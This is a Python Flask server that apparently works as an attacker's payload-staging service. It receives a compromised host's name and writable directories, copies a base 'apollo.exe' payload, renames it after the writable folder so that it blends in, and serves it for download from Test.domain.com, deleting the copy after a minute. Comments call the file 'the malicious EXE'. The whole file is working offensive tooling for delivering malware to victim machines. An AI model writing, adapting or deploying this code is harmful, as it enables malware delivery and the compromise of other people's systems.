from flask import Flask, request, jsonify
import json
import os
from datetime import datetime
import ntpath ## Use this instead of os for getting new file name
import shutil
from flask import send_from_directory
import threading
import time


app = Flask(__name__)

LOG_FILE = '/tmp/logs/request_log.txt'  # Sends a log file for testing.

## This is to remove the created folder and file after creation.
def delayed_cleanup(file_path, folder_path, delay=60):
    time.sleep(delay)
    try:
        if os.path.exists(file_path):
            os.remove(file_path)
        if os.path.exists(folder_path) and not os.listdir(folder_path):
            os.rmdir(folder_path)
    except Exception as e:
        print(f"Cleanup error: {e}")

### Logs incoming requests for testing
def log_request(data):
    try:
        with open(LOG_FILE, 'a') as f:
            f.write(f"{datetime.now().isoformat()} - {json.dumps(data)}\n")
    except Exception as e:
        print(f"Logging error: {e}")

### This is to take the writeiable directory and grab just the final portion to name the malicious EXE
def Find_EXE_Name(path):
    path = path.rstrip("\\/")
    last_folder = ntpath.basename(path)
    return last_folder.split(" ")[0]


def process_data(data):
    Vuln_Path = data.get('Writeable_Directories', 'unknown')
    Machine = data.get('Hostname', 'unknown')
    New_EXE_Name = Find_EXE_Name(Vuln_Path)
    base_file = '/var/www/html/payloads/apollo.exe'
    new_folder = f'/var/www/html/payloads/{Machine}'
    new_file = f'{new_folder}/{New_EXE_Name}.exe'

    os.makedirs(f'/var/www/html/payloads/{Machine}', exist_ok=True) ## Checks to ensure folder path is there
    shutil.copyfile(base_file, new_file) ## This will copy the base payload and create a new version with new EXE name

    threading.Thread(
        target=delayed_cleanup,
        args=(new_file, new_folder, 60),
        daemon=True
    ).start()


    Payload = {
        'Executable': f"http://Test.domain.com:6555/payloads/{Machine}/{New_EXE_Name}.exe"
    }

    return Payload

@app.route('/distributor', methods=['POST'])
def distributor():
    try:
        data = request.get_json(force=True)

        # 1. Log data
        log_request(data)

        # 2. Process data
        Payload = process_data(data)

        # 3. Return response
        return jsonify({
            'Payload': Payload
        }), 200

    except Exception as e:
        return jsonify({'message': 'Error', 'error': str(e)}), 500

## This is the follow on download URL that will be provided
@app.route('/payloads/<machine>/<filename>', methods=['GET'])
def download_payload(machine, filename):
    try:
        return send_from_directory(f'/var/www/html/payloads/{machine}', filename, as_attachment=True)
    except Exception as e:
        return jsonify({'message': 'Download failed', 'error': str(e)}), 404

if __name__ == "__main__":
    app.run(host='127.0.0.1', port=5000)